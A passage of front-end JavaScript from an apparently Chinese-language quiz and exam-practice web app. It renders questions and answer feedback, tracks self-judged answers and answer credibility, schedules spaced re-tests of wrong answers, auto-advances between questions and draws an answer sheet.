      meta.innerHTML = '<span class="pill">' + (TYPE[q.t] || "单选") + "</span>" +
        (q.paper ? '<span class="pill paperpill">' + esc(q.paper) + "</span>" : "") +
        (q.sec ? '<span class="pill secpill">' + esc(q.sec) + "</span>" : "") +
        (q.group ? '<span class="mono">' + esc(q.group) + "</span>" : "") +
        (q.score ? '<span class="pill scorepill">' + q.score + " 分</span>" : "") +
        '<span class="mono">第 ' + (q.no || "—") + " 题</span>" +
        (srcRec(q) ? '<span class="pill srcpill">答案存异</span>' : "") +
        (noKey(q) ? '<span class="pill selfpill">未给答案</span>' : "") +
        '<button class="qmeta-more" id="qmetaMore" aria-expanded="false" title="展开全部标签">⋯</button>';
    } else {
      meta.innerHTML = mFull + (SET.lean ? '<button class="qmeta-more" id="qmetaMore" aria-expanded="true" title="收起标签">×</button>' : "");
    }
    stem.className = "stem" + (S.ghosted ? " ghost" : "");
    stem.innerHTML = srcFlagHtml(q) + fmtStem(q.q) +
      (q.tip ? '<div class="qtip">' + esc(q.tip) + "</div>" : "");
    var sc = store.sched[q.id];
    var redo = !!(sc && sc.s > 0 && sc.s < 4);
    var draft = S.draft[q.id];
    var rec = store.ans[q.id];
    var showRec = !!rec && !draft;
    var picks = draft || (rec ? rec.p : []);
    if (isFill(q)) {
      opts.innerHTML = '<div class="fillbox">' +
        (q.tip ? "" : '<div class="fill-hint">填空题：先自己写，提交后对照参考答案判对错</div>') +
        '<input class="fillin" id="fillIn" type="text" autocomplete="off" ' +
        'placeholder="在这里写你的答案" value="' + esc(showRec && rec ? rec.txt || "" : "") + '"' +
        (showRec ? ' disabled' : '') + '>' +
        (showRec ? '<div class="fillans"><span class="lab">参考答案</span><b>' + esc(q.af || "原卷没写") + '</b></div>' : '') +
        '</div>';
    } else {
      var ord = optOrder(q);
      opts.innerHTML = ord.map(function (i) {
        var txt = q.o[i];
        var sel = picks.indexOf(LETTERS[i]) > -1;
        var cls = "opt" + (sel ? " sel" : "");
        if (showRec && !noKey(q)) {
          var isRight = (q.a || []).indexOf(LETTERS[i]) > -1;
          if (isRight) cls += " right";
          else if (sel) cls += " wrong";
        }
        return '<button class="' + cls + '" data-opt="' + i + '"><span class="l">' + LETTERS[i] + '</span><span>' + fmtOpt(txt) + '</span></button>';
      }).join("") +
        (SET.optShuffle && q.o.length > 2
          ? '<div class="optnote">选项已乱序 · 字母仍是原卷字母，答案与答题卡照旧对得上</div>' : "");
      Array.prototype.forEach.call(opts.querySelectorAll(".opt"), function (b) {
        b.addEventListener("click", function () { pick(parseInt(b.getAttribute("data-opt"), 10)); });
      });
    }
    var markBtn = document.getElementById("markBtn");
    markBtn.textContent = store.mark.indexOf(q.id) > -1 ? "已标记 ×" : "标记本题";
    var peekBox = document.getElementById("ansPeekBox"), peekBtn = document.getElementById("ansPeek");
    if (peekBox) { peekBox.hidden = true; peekBox.innerHTML = ""; }
    if (peekBtn) peekBtn.textContent = "查看参考答案";
    document.getElementById("submitBtn").textContent = S.recite ? "速记模式 · 直接看答案"
      : (showRec ? "已提交" : (isFill(q) ? "提交并对照答案" : (noKey(q) ? "提交并自判" : (redo ? "提交复述" : "提交答案"))));
    document.getElementById("submitBtn").disabled = S.recite || showRec;
    document.getElementById("ghostBtn").textContent = S.ghosted ? "还原题干" : "遮题回忆";
    if (S.recite) renderRecite(q);
    else if (S.selfJudge && S.selfJudge.id === q.id) renderSelfJudge(q);
    else if (showRec) renderFb(q, rec);
    else fb.hidden = true;

    var vp = document.getElementById("verifyPanel");
    if (vp) vp.hidden = !S.verifyMode;
  }

  /* 标签展开 / 判分口径切换（题面上直接点，不绕设置面板） */
  document.addEventListener("click", function (e) {
    var t = e.target;
    if (t && t.id === "qmetaMore") { S.metaOpen = !S.metaOpen; renderQ(); return; }
    var b = t && t.closest ? t.closest("[data-ansmode]") : null;
    if (b) {
      e.preventDefault();
      SET.ansMode = b.getAttribute("data-ansmode");
      saveSet();
      applyAnsMode();
      renderSettings();
      refreshReading();
      flashNav(SET.ansMode === "doc" ? "已改按文档答案判分" : "已改按本站复核答案判分");
    }
  });

  (function bindVerifyPanel() {
    var btn = document.getElementById("verifyBtn"), panel = document.getElementById("verifyPanel");
    if (!btn || !panel) return;
    var spaceUrl = "https://talent.shixizhi.huawei.com/h5/weportal/#/mapFreedom/1621422414293909506";
    var link = document.getElementById("vpOpenSpace");
    if (link) link.href = spaceUrl;

    function jumpNextDoubt() {
      for (var k = S.i + 1; k < S.items.length; k++) {
        if (verifyStatus(S.items[k]).status === "doubt") { S.i = k; renderQ(); return; }
      }
      renderQ();
    }
    btn.addEventListener("click", function () {
      S.verifyMode = true; renderQ();
    });
    document.getElementById("vpExit").addEventListener("click", function () {
      S.verifyMode = false; renderQ();
    });
    document.getElementById("vpOk").addEventListener("click", function () {
      var q = S.items[S.i];
      setPlatform(q.id, true);
      jumpNextDoubt();
    });
    document.getElementById("vpBad").addEventListener("click", function () {
      var q = S.items[S.i];
      setPlatform(q.id, false);
      if (window.confirm) {
        window.alert("已记录平台判错：该题原卷答案与平台不符，请勿按原答案记忆，可在标记后人工复核。");
      }
      jumpNextDoubt();
    });
    document.getElementById("vpDoubtOnly").addEventListener("click", jumpNextDoubt);
  })();
  (function bindAnsPeek() {
    var btn = document.getElementById("ansPeek"), box = document.getElementById("ansPeekBox");
    if (!btn || !box) return;
    btn.addEventListener("click", function () {
      var q = S.items[S.i];
      if (!q) return;
      if (!box.hidden) {
        box.hidden = true; btn.textContent = "查看参考答案"; return;
      }
      if (isFill(q)) {
        box.className = "anspeek";
        box.innerHTML = '<span class="ap-lab">参考答案</span><b>' + esc(q.af || "原卷没写") + "</b>";
      } else if (noKey(q)) {
        box.className = "anspeek nokey";
        box.innerHTML = '<span class="ap-lab">本题平台未给答案</span>提交后走自判：你自己判对 / 判错，结果进绿档或错题，不替它编答案。';
      } else {
        box.className = "anspeek";
        box.innerHTML = '<span class="ap-lab">参考答案</span><b>' + esc(fmtAns(q)) +
          "</b><span class=\"ap-txt\">" + esc(ansText(q)) + "</span>";
      }
      var vs = verifyStatus(q);
      box.innerHTML += '<span class="ap-ver v-' + vs.status + '">' + esc(VLABEL[vs.status] || vs.status) +
        '<em>' + esc(vs.reason || "") + "</em></span>";
      box.hidden = false;
      btn.textContent = "收起参考答案";
    });
  })();

  function renderSelfJudge(q) {
    var fb = document.getElementById("fb");
    var sj = S.selfJudge;
    if (!fb || !sj) return;
    fb.hidden = false;
    if (isFill(q)) {
      var fullF = SET.read === "full";
      var cfF = credOf(q);
      fb.innerHTML = '<div class="verdict self">对照参考答案，自己判这一次' +
        '<span class="mono" style="font-weight:400;color:var(--mute);margin-left:8px">填空自判</span></div>' +
        '<div class="ansbox">参考答案：<b>' + esc(q.af || "原卷没写") + '</b></div>' +
        (fullF ? credHtml(cfF) + knowHtml(q) : '') +
        '<div class="fb-brief"><span class="lab">你写的</span>' + esc(sj.txt || "（空着）") + '</div>' +
        (fullF ? '<div class="fb-brief"><span class="lab">' + (q.ex && q.ex.w ? "解析" : "记法") + '</span>' +
          (q.ex && q.ex.w ? esc(q.ex.w)
            : '填空只考一个词，把题干限定词和这个词绑成一对：' +
              esc(pickKeyword(q.q) || (q.topic || "考点")) + ' → ' + esc(q.af || "答案")) + '</div>' : '') +
        (fullF && q.ex && q.ex.s ? '<div class="expl-sub">解析出处：' + esc(q.ex.s) + '</div>' : '') +
        '<div class="fb-actions">' +
        '<button class="btn-main" id="selfOk">记对了（进绿档）</button>' +
        '<button class="btn-line" id="selfNo">没记住（进错题）</button>' +
        '</div>';
      document.getElementById("selfOk").addEventListener("click", function () { judgeSelf(true); });
      document.getElementById("selfNo").addEventListener("click", function () { judgeSelf(false); });
      return;
    }
    fb.innerHTML = '<div class="verdict self">平台未提供本题答案' +
      '<span class="mono" style="font-weight:400;color:var(--mute);margin-left:8px">自判记录</span></div>' +
      (q.doubtNote ? '<div class="notebox warn"><b>为什么没给答案</b>' + esc(q.doubtNote) + '</div>' : '') +
      '<div class="fb-brief"><span class="lab">自判</span>你选了 <b>' + esc(sj.p.join("、")) + '</b>。按你自己的判断记这一次——判对就进绿档，判错就进错题和复测排期。</div>' +
      '<div class="fb-actions">' +
      '<button class="btn-main" id="selfOk">我判对了</button>' +
      '<button class="btn-line" id="selfNo">我判错了</button>' +
      '</div>';
    document.getElementById("selfOk").addEventListener("click", function () { judgeSelf(true); });
    document.getElementById("selfNo").addEventListener("click", function () { judgeSelf(false); });
  }

  function whyText(q) {
    if (noKey(q)) return "本题平台未给答案：先把选项差异落到「" + (q.topic || "未归类") + "」这组，再自己判对错，靠后面的复测收敛。";
    if (q.ex && q.ex.w) return q.ex.w;   /* 逐题真解析优先，模板句只兜底 */
    var cached = store.cache[q.id];
    if (cached && cached.why) return cached.why;
    var right = (q.a || []).slice().sort().join("、");
    var kw = pickKeyword(q.q) || (q.topic || "考点");
    var rightTxt = (q.a || []).map(function (l) { return q.o[LETTERS.indexOf(l)] || ""; }).filter(Boolean).join(" / ");
    if (rightTxt.length > 56) rightTxt = rightTxt.slice(0, 54) + "…";
    var gist = (DATA && DATA.gists && DATA.gists[q.topic]) || q.tg || "";
    return (gist ? gist + " " : "") +
      "本题为" + (TYPE[q.t] || "单选") + "，正确项 " + right + (rightTxt ? "（" + rightTxt + "）" : "") +
      (kw === (q.topic || "") ? "；先在「" + (q.topic || "未归类") + "」这组里比对选项差异，再核对答案。"
        : "；看到题干里的「" + kw + "」，先落到「" + (q.topic || "未归类") + "」再核对答案。");
  }

  /* 可信度四档：由已有的验证链路口径换算，不另编一套 */
  function credOf(q) {
    if (noKey(q)) return { lv: "存疑", cls: "doubt", why: "平台没给答案，站内也不编，只能自判" };
    var v = verifyStatus(q), s = v.status;
    var map = {
      platform: ["高", "ok"],
      consistent: ["高", "ok"],
      corrected: ["高", "ok"],
      reviewed: ["中", "mid"],
      docv: ["中", "mid"],
      src: ["中", "mid"],
      doubt: ["存疑", "doubt"]
    };
    var hit = map[s] || ["中", "mid"];
    return { lv: hit[0], cls: hit[1], why: v.reason || "" };
  }

  function credHtml(c) {
    if (!c) return "";
    return '<div class="credbox"><span class="crd ' + c.cls + '">可信度 · ' + c.lv + '</span>' +
      '<span class="crd-why">' + esc(c.why) + '</span></div>';
  }

  function knowHtml(q) {
    var topic = q.topic || "未归类";
    var same = S.items.filter(function (x) { return (x.topic || "未归类") === topic; });
    var hay = (q.q || "") + " " + (q.o || []).join(" ");
    var kws = KWS.filter(function (w) { return hay.indexOf(w) > -1; }).slice(0, 4);
    return '<div class="knowbox"><span class="lab">知识点</span><b>' + esc(topic) + '</b>' +
      '<span class="ksub">本章 ' + same.length + ' 题' +
      (kws.length ? ' · 关键词 ' + esc(kws.join(" / ")) : '') + '</span></div>';
  }

  /* 极简档：只给答案，一个字解析都不带 */
  function renderFbLean(q, rec) {
    var fb = document.getElementById("fb");
    fb.hidden = false;
    var ok = rec.ok;
    var body;
    if (isFill(q)) {
      body = '<div class="ansbox leanans">参考答案：<b>' + esc(q.af || "原卷没写") + '</b></div>';
    } else if (noKey(q)) {
      body = '<div class="ansbox leanans">本题平台未给答案</div>';
    } else {
      body = '<div class="ansbox leanans">正确答案：<b>' + (q.a || []).slice().sort().join("、") + '</b></div>';
    }
    fb.innerHTML =
      '<div class="verdict lean ' + (ok ? "ok" : "no") + '">' + (ok ? "答对" : "答错") + '</div>' +
      body +
      '<div class="fb-actions"><button class="btn-main next" id="fbNext">下一题</button></div>';
    var n = document.getElementById("fbNext");
    if (n) n.addEventListener("click", function () { go(1); });
  }

  function renderFb(q, rec) {
    var fb = document.getElementById("fb");
    fb.hidden = false;
    var ok = rec.ok;
    if (SET.read !== "full") { renderFbLean(q, rec); return; }
    if (isFill(q)) {
      var tierf = TIER[q.tier] || { t: "未分档", n: "" };
      var cf = credOf(q);
      fb.innerHTML =
        '<div class="verdict ' + (ok ? "ok" : "no") + '">' + (ok ? "记对了" : "没记住") +
        '<span class="mono" style="font-weight:400;color:var(--mute);margin-left:8px">填空 · 自判</span></div>' +
        '<div class="ansbox">参考答案：<b>' + esc(q.af || "原卷没写") + '</b></div>' +
        credHtml(cf) + knowHtml(q) +
        '<div class="choice ' + (ok ? "ok" : "") + '">' + '你写的：' + esc(rec.txt || "（空着）") + '</div>' +
        '<div class="fb-brief"><span class="lab">' + (q.ex && q.ex.w ? "解析" : "记法") + '</span>' +
        (q.ex && q.ex.w ? esc(q.ex.w)
          : '填空只考一个词，把题干限定词和这个词绑成一对：' +
            esc(pickKeyword(q.q) || (q.topic || "考点")) + ' → ' + esc(q.af || "答案")) + '</div>' +
        '<div class="fb-actions">' +
        '<button class="btn-line mem-open" id="memOpen">进入背题模式</button>' +
        '<button class="btn-line" id="fbPaper">看整卷结果</button>' +
        '<button class="btn-main next" id="fbNext">下一题</button>' +
        '</div>';
      var mo2 = document.getElementById("memOpen");
      if (mo2) mo2.addEventListener("click", function () { openMem(S.items, S.i, document.getElementById("stageBank").textContent); });
      var fp2 = document.getElementById("fbPaper");
      if (fp2) fp2.addEventListener("click", function () { openPaper(paperScope(), paperTitle(), "result"); });
      var fn2 = document.getElementById("fbNext");
      if (fn2) fn2.addEventListener("click", function () { go(1); });
      return;
    }
    var right = (q.a || []).slice().sort().join("、");
    var cached = store.cache[q.id];
    var trap = cached && cached.trap ? cached.trap : defaultTrap(q, rec);
    var anchor = cached && cached.anchor ? cached.anchor : defaultAnchor(q);
    var tier = TIER[q.tier] || { t: "未分档", n: "" };
    var why = whyText(q);
    var picks = (rec.p || []).join("、") || "未选";
    var pickTxt = ansPickText(q, rec.p);
    var age = store.wrongAt[q.id] ? Math.floor((Date.now() - store.wrongAt[q.id]) / 86400000) : null;
    var aiReady = !!lmApi();
    var full = SET.read === "full";
    var detail =
      (q.ex && q.ex.d ? '<dl><dt>辨析</dt><dd>' + esc(q.ex.d) + '</dd></dl>' : '') +
      (q.ex && q.ex.w && ok ? '<dl><dt>易错点</dt><dd>' + esc(trap) + '</dd></dl>' :
        (q.ex && q.ex.w ? '' : '<dl><dt>错因</dt><dd>' + esc(trap) + '</dd></dl>')) +
      (age !== null ? '<div class="expl-sub">首错在 ' + age + ' 天前 · 按二次重测：第 3 天遮住答案复述，第 7 天回原题库重做</div>' : '') +
      '<div class="expl-sub">' + esc(schedLine(q)) + '</div>' +
      (q.ex && q.ex.s ? '<div class="expl-sub">解析出处：' + esc(q.ex.s) + '</div>' : '') +
      '<div class="anchor">视觉锚点：' + esc(anchor) + '</div>' +
      (aiReady ? '<button class="btn-line ai-btn" id="aiGen" style="margin-top:8px">' + (cached ? "重新生成解析（本机模型）" : "生成深度解析（本机模型）") + '</button>' : '');
    var moreBlock = full
      ? '<div class="fb-more open"><div class="fb-more-h">完整解析 · ' + ((q.ex && q.ex.w) ? "排期 / 出处 / 锚点" : (ok ? "易错点" : "错因") + " / 锚点 / 排期") + '</div><div class="expl">' + detail + '</div></div>'
      : '<details class="fb-more"><summary>' + (ok ? "易错点" : "错因") + '、视觉锚点与复测排期</summary><div class="expl">' + detail + '</div></details>';
    fb.innerHTML =
      '<div class="verdict ' + (ok ? "ok" : "no") + '">' + (ok ? "答对" : "答错") + (rec.self ? "（自判）" : "") +
      '<span class="mono" style="font-weight:400;color:var(--mute);margin-left:8px">' + tier.t + ' · ' + tier.n + '</span></div>' +
      (noKey(q)
        ? '<div class="ansbox">平台未给答案 · 本题按自判记录</div>'
        : '<div class="ansbox">正确答案：<b>' + right + '</b>　' + esc(ansText(q)) + '</div>') +
      credHtml(credOf(q)) + knowHtml(q) +
      (q.answerNote ? '<div class="notebox"><b>答案来由</b>' + esc(q.answerNote) + '</div>' : '') +
      (q.doubtNote ? '<div class="notebox warn"><b>为什么没给答案</b>' + esc(q.doubtNote) + '</div>' : '') +
      '<div class="fb-brief"><span class="lab">解析</span>' + esc(why) + '</div>' +
      '<div class="choice ' + (ok ? "ok" : "") + '">' + '你的选择：' + esc(picks) + (pickTxt ? '（' + esc(pickTxt) + '）' : '') + '</div>' +
      moreBlock +
      '<div class="fb-actions">' +
      '<button class="btn-line mem-open" id="memOpen">进入背题模式</button>' +
      '<button class="btn-line" id="fbPaper">看整卷结果</button>' +
      '<button class="btn-main next" id="fbNext">下一题</button>' +
      '</div>';
    var mo = document.getElementById("memOpen");
    if (mo) mo.addEventListener("click", function () { openMem(S.items, S.i, document.getElementById("stageBank").textContent); });
    var fp = document.getElementById("fbPaper");
    if (fp) fp.addEventListener("click", function () { openPaper(paperScope(), paperTitle(), "result"); });
    var fn = document.getElementById("fbNext");
    if (fn) fn.addEventListener("click", function () { go(1); });
    var g = document.getElementById("aiGen");
    if (g) g.addEventListener("click", function () { aiExplain(q, g); });
  }

  function ansPickText(q, picks) {
    var idx = (picks || []).map(function (l) { return LETTERS.indexOf(String(l).toUpperCase()); });
    return idx.map(function (i) { return i >= 0 && q.o[i] ? q.o[i] : ""; }).filter(Boolean).join(" / ");
  }

  function defaultTrap(q, rec) {
    var miss = (q.a || []).filter(function (l) { return rec.p.indexOf(l) === -1; });
    if (q.t === "m") {
      if (rec.ok) {
        return "多选最容易漏选：本题正确答案共 " + (q.a || []).length + " 项，少选一项就算错，下次仍要按项核对。";
      }
      return "多选失分几乎都在漏选：本题正确答案共 " + (q.a || []).length + " 项" +
        (miss.length ? "，你漏了 " + miss.join("、") : "，你多选了不该选的项") + "。";
    }
    if (q.t === "j") {
      return "判断题先看绝对化表述：出现「一定 / 必须 / 全部 / 无法 / 只能」时先按错处理，再找例外。";
    }
    return "单选错在近邻概念：本考点里几个术语容易被互换，题干问的是「不属于 / 最 / 直接」哪一个，先圈住这三个词。";
  }
  function defaultAnchor(q) {
    var kw = pickKeyword(q.q);
    var a = ansText(q) || ("选项 " + fmtAns(q));
    if (!kw) return "把答案「" + a + "」和题干里的限定词绑成一幅画面，下次见到同一个限定词就想起它。";
    return "把「" + kw + "」和「" + a + "」绑成一幅画面：看到 " + kw + "，画面直接落到这个答案上。";
  }
  function pickKeyword(text) {
    for (var i = 0; i < KWS.length; i++) {
      if (text.indexOf(KWS[i]) > -1) return KWS[i];
    }
    return "";
  }

  function renderRecite(q) {
    var fb = document.getElementById("fb");
    var tier = TIER[q.tier] || { t: "未分档", n: "" };
    var right = (q.a || []).slice().sort().join("、");
    var kw = pickKeyword(q.q) || (q.topic || "考点");
    var cached = store.cache[q.id];
    var wrongs = LETTERS.slice(0, q.o.length).filter(function (l) { return (q.a || []).indexOf(l) === -1; });
    fb.hidden = false;
    fb.innerHTML =
      '<div class="verdict ok">速记扫读<span class="mono" style="font-weight:400;color:var(--mute);margin-left:8px">' + tier.t + ' · ' + tier.n + '</span></div>' +
      (isFill(q)
        ? '<div class="ansbox">参考答案：<b>' + esc(q.af || "原卷没写") + '</b></div>'
        : (noKey(q)
          ? '<div class="ansbox">平台未给答案 · 速记只能扫题干与选项，判断靠自己</div>'
          : '<div class="ansbox">正确答案：<b>' + right + '</b>　' + esc(ansText(q)) + '</div>')) +
      '<div class="expl">' +
      '<div><span class="lab">一句话</span>' + esc(cached && cached.why ? cached.why : ('看到「' + kw + '」就落 ' + right + '，这是本题唯一的触发器。')) + '</div>' +
      (wrongs.length ? '<div class="choice"> 干扰项：' + wrongs.join("、") + '，扫读时直接划掉</div>' : '') +
      '<div class="anchor">视觉锚点：' + esc(cached && cached.anchor ? cached.anchor : defaultAnchor(q)) + '</div>' +
      '</div>' +
      '<div class="fb-actions"><button class="btn-main next" id="fbNextRecite">下一题</button></div>';
    var nr = document.getElementById("fbNextRecite");
    if (nr) nr.addEventListener("click", function () { go(1); });
  }

  function pick(i) {
    if (S.recite) return;
    var q = S.items[S.i];
    if (!q) return;
    var sc = store.sched[q.id];
    if (store.ans[q.id] && !(sc && sc.s > 0 && sc.s < 4)) return;
    var L = LETTERS[i];
    var picks = (S.draft[q.id] || []).slice();
    if (q.t === "m") {
      var at = picks.indexOf(L);
      if (at > -1) picks.splice(at, 1); else picks.push(L);
    } else {
      picks = [L];
    }
    S.draft[q.id] = picks;
    renderQ();
    /* 单选 / 判断：点中即判，判完交给自动跳题。多选必须留「提交答案」，填空要先写再提交。 */
    if (SET.quickPick && q.t !== "m" && !noKey(q) && !isFill(q)) {
      setTimeout(function () {
        var now = S.items[S.i];
        if (now && now.id === q.id) submit();
      }, 120);
    }
  }

  function applySched(q, rec) {
    var sc = store.sched[q.id] || { s: 0, next: 0 };
    if (!rec.ok) {
      sc.s = 1; sc.at = Date.now(); sc.next = Date.now() + 3 * DAY;
      store.sched[q.id] = sc;
      if (store.wrong.indexOf(q.id) === -1) store.wrong.push(q.id);
      if (!store.wrongAt) store.wrongAt = {};
      if (!store.wrongAt[q.id]) store.wrongAt[q.id] = Date.now();
    } else {
      if (sc.s === 1) {
        sc.s = 2;
        var base7 = (store.wrongAt[q.id] || Date.now()) + 7 * DAY;
        sc.next = base7 <= Date.now() ? Date.now() + DAY : base7;
      } else if (sc.s >= 2) {
        sc.s = 4; sc.next = 0;
      } else {
        sc.s = 0; sc.next = 0;
      }
      store.sched[q.id] = sc;
      if (sc.s === 0 || sc.s === 4) {
        var wi = store.wrong.indexOf(q.id);
        if (wi > -1) store.wrong.splice(wi, 1);
      }
    }
  }

  function logDay(rec) {
    if (!store.log) store.log = {};
    var d = new Date();
    var k = d.getFullYear() + "-" + ("0" + (d.getMonth() + 1)).slice(-2) + "-" + ("0" + d.getDate()).slice(-2);
    var o = store.log[k] || { n: 0, ok: 0 };
    o.n++; if (rec && rec.ok) o.ok++;
    store.log[k] = o;
  }

  /* ---------- 每题累计：做过几次、对过几次 ----------
     同一题重做一遍，ans 会被新判定覆盖，次数就丢了——这就是「重复练习留不下数据」的根。
     tries 单独记，不随「重做本组」「切题库」清，只有「清空本机记录」才清。 */
  function triesTouch(q, rec) {
    if (!store.tries) store.tries = {};
    var t = store.tries[q.id] || { n: 0, ok: 0, at: 0 };
    t.n++; if (rec && rec.ok) t.ok++;
    t.at = Date.now();
    store.tries[q.id] = t;
  }

  /* ---------- 答完自动切下一题 ----------
    平台式连贯做题：判定落记录后按设定节奏往前推一格，不再要求手点「下一题」。
    设成 0 就退回手动；题目已手动切走、面板被遮挡时定时器会自动作废，不会抢跳。 */
  var NEXT_T = null, NEXT_FOR = null;
  function clearNextTimer() {
    if (NEXT_T) { clearTimeout(NEXT_T); NEXT_T = null; }
    NEXT_FOR = null;
  }
  function nextStepLabel(v) {
    v = String(v == null ? SET.autoNext : v);
    if (v === "now") return "立即";
    return v === "0" ? "关" : v + " 秒";
  }
  function renderAutoNextBtn() {
    var b = document.getElementById("autoNextBtn");
    if (!b) return;
    var on = String(SET.autoNext) !== "0";
    b.textContent = "自动跳题 · " + nextStepLabel();
    b.classList.toggle("on", on);
    b.setAttribute("aria-pressed", on ? "true" : "false");
    b.title = !on ? "当前答完停在本题，点一下开启自动切题（A）"
      : (String(SET.autoNext) === "now"
        ? "判定一落屏就切下一题（0 秒档），点一下换档（A）"
        : "判定后 " + SET.autoNext + " 秒自动切下一题，点一下换档（A）");
  }
  function cycleAutoNext() {
    var steps = ["now", "1.5", "3.5", "0"];
    var at = steps.indexOf(String(SET.autoNext));
    SET.autoNext = steps[(at + 1) % steps.length];
    saveSet();
    renderAutoNextBtn();
    renderSettings();
    flashNav(SET.autoNext === "0" ? "自动跳题已关：答完停在本题看解析"
      : (SET.autoNext === "now" ? "自动跳题：0 秒档，判定即切下一题" : "自动跳题：" + SET.autoNext + " 秒后切下一题"));
  }
  function advanceNext() {
    if (!S.items.length) return false;
    /* 连着做时自动跳过"已经做过、也不在复测档"的题，落到下一道真正要做的 */
    var n = S.i + 1, skipped = 0;
    while (n < S.items.length && isSettled(S.items[n])) { n++; skipped++; }
    if (n < S.items.length) {
      S.i = n; S.ghosted = false; S.selfJudge = null;
      renderAll();
      var qm = document.querySelector(".qmain"); if (qm) qm.scrollTop = 0;
      if (skipped) flashNav("跳过 " + skipped + " 道已做的题");
      return true;
    }
    flashNav("本卷最后一题（共 " + S.items.length + " 题），开答题卡回看或换题型卷");
    return false;
  }
  function isSettled(q) {
    if (!store.ans[q.id]) return false;
    var sc = store.sched[q.id];
    return !(sc && sc.s > 0 && sc.s < 4);
  }
  function queueNext(qid, rec) {
    clearNextTimer();
    var isNow = String(SET.autoNext) === "now";
    var sec = isNow ? 0 : parseFloat(SET.autoNext);
    if (!isNow && !sec) return;
    NEXT_FOR = qid;
    /* 0 秒档不真的是 0 毫秒：留一帧（约 80 毫秒）让对错配色先落屏，眼睛能接到，
       接着立刻切题，不做任何等待。 */
    NEXT_T = setTimeout(function () {
      NEXT_T = null;
      if (NEXT_FOR !== qid) return;
      NEXT_FOR = null;
      var cur = S.items[S.i];
      if (!cur || cur.id !== qid) return;
      var stg = document.getElementById("stage");
      if (!stg || stg.hidden) return;
      var setOv = document.getElementById("setOv");
      if (setOv && !setOv.hidden) return;
      var memOv = document.getElementById("memOv");
      if (memOv && !memOv.hidden) return;
      if (isNow && rec) flashNav((rec.ok ? "对" : "错") + " · 0 秒切下一题");
      advanceNext();
    }, isNow ? 80 : sec * 1000);
  }

  function finalize(q, rec) {
    delete S.draft[q.id];
    store.ans[q.id] = rec;
    applySched(q, rec);
    logDay(rec);
    triesTouch(q, rec);
    histTouch(!!rec.ok);
    if (S.seg) segNote(q, !!rec.ok);
    persist();
    renderQ(); renderSheet(); renderProgress(); renderPlan(); renderMyRec();
    queueNext(q.id, rec);
  }

  function judgeSelf(ok) {
    var q = S.items[S.i], sj = S.selfJudge;
    if (!q || !sj || sj.id !== q.id) return;
    var rec = { p: sj.p.slice(), ok: !!ok, self: true };
    if (sj.txt !== undefined) rec.txt = sj.txt;
    S.selfJudge = null;
    finalize(q, rec);
    flashNav(ok ? "已记为答对（自判，进入绿档）" : "已记为答错（自判，进错题与复测）");
  }

  function submit() {
    var q = S.items[S.i];
    if (!q) return;
    if (isFill(q)) {
      var vin = document.getElementById("fillIn");
      var txt = vin ? String(vin.value || "").trim() : "";
      if (!txt) { flashNav("空着也算没记住，先写一个再看答案"); }
      S.selfJudge = { id: q.id, p: [], txt: txt };
      delete S.draft[q.id];
      renderQ();
      return;
    }
    var sc0 = store.sched[q.id];
    if (store.ans[q.id] && !(sc0 && sc0.s > 0 && sc0.s < 4)) return;
    var picks = S.draft[q.id] || [];
    if (!picks.length) { flashNav("先选一个选项"); return; }
    if (noKey(q)) {
      S.selfJudge = { id: q.id, p: picks.slice() };
      delete S.draft[q.id];
      renderQ();
      return;
    }
    var rec = { p: picks.slice(), ok: false };
    var right = (q.a || []).slice().sort().join(",");
    var mine = rec.p.slice().sort().join(",");
    rec.ok = right === mine;
    finalize(q, rec);
  }

  var SHEET_KEY = null, SHEET_CELLS = [], SHEET_GEN = 0;

  function sheetCellClass(q, i) {
    var cls = "cell";
    if (isWrongNow(q)) cls += " no";
    else if (isMastered(q)) cls += " ok";
    if (i === S.i) cls += " cur";
    if (store.mark.indexOf(q.id) > -1) cls += " mk";
    return cls;
  }

  function sheetJumpCell(i) {
    var q = S.items[i], t = (store.tries || {})[q.id];
    var badge = t && t.n > 1 ? '<i class="tn">' + t.n + '</i>' : '';
    var tip = t && t.n ? ("做过 " + t.n + " 次，对 " + t.ok + " 次") : "还没做过";
    return '<button class="' + sheetCellClass(q, i) + '" data-jump="' + i + '" title="' + tip + '">' + (i + 1) + badge + '</button>';
  }

  function sheetFillRest(sheet, key) {
    SHEET_GEN++;
    var gen = SHEET_GEN;
    var step = function () {
      if (gen !== SHEET_GEN || SHEET_KEY !== key) return;
      var from = sheet.children.length;
      var end = Math.min(from + 60, S.items.length), html = "";
      for (var i = from; i < end; i++) html += sheetJumpCell(i);
      if (html) sheet.insertAdjacentHTML("beforeend", html);
      SHEET_CELLS = Array.prototype.slice.call(sheet.children);
      if (end < S.items.length) setTimeout(step, 0);
    };
    setTimeout(step, 0);
  }

  function renderSheet() {
    var sheet = document.getElementById("sheet");
    if (!sheet.__jumpBound) {
      sheet.__jumpBound = true;
      sheet.addEventListener("click", function (ev) {
        var t = ev.target && ev.target.closest ? ev.target.closest("[data-jump]") : null;
        if (!t || !sheet.contains(t)) return;
        S.i = parseInt(t.getAttribute("data-jump"), 10); S.ghosted = false; S.selfJudge = null;
        renderQ(); renderSheet(); renderProgress();
      });
    }
    if (S.qa) {
      SHEET_GEN++; SHEET_KEY = null; SHEET_CELLS = [];
      sheet.className = "qa-list";
      sheet.innerHTML = S.items.map(function (q, i) {
        return '<div class="qa-row" data-jump="' + i + '"><span>' + (i + 1) + '. 第 ' + (q.no || i + 1) + ' 题</span><b>' +
          ((q.a || []).join("、") || (q.af ? "填空·" + q.af : "—")) + '</b></div>';
      }).join("");
      return;
    }
    sheet.className = "sheet";
    var key = S.items.length + "|" + (S.items.length ? S.items[0].id + "-" + S.items[S.items.length - 1].id : "");
    if (key !== SHEET_KEY) {
      SHEET_KEY = key; SHEET_GEN++;
      var head = Math.min(60, S.items.length), headHTML = "";
      for (var h = 0; h < head; h++) headHTML += sheetJumpCell(h);
      sheet.innerHTML = headHTML;
      SHEET_CELLS = Array.prototype.slice.call(sheet.children);
      if (head < S.items.length) sheetFillRest(sheet, key, head);
      return;
    }
    var n = Math.min(SHEET_CELLS.length, S.items.length);
    for (var i = 0; i < n; i++) {
      var cls = sheetCellClass(S.items[i], i);
      if (SHEET_CELLS[i].className !== cls) SHEET_CELLS[i].className = cls;
      /* 累计次数角标：只在重做后出现，所以不能只靠首次渲染，每次刷新都对齐一遍 */
      var t = (store.tries || {})[S.items[i].id];
      var want = t && t.n > 1 ? String(t.n) : "";
      var mark = SHEET_CELLS[i].querySelector(".tn");
      if (want) {
        if (!mark) {
          mark = document.createElement("i");
          mark.className = "tn";
          SHEET_CELLS[i].appendChild(mark);
        }
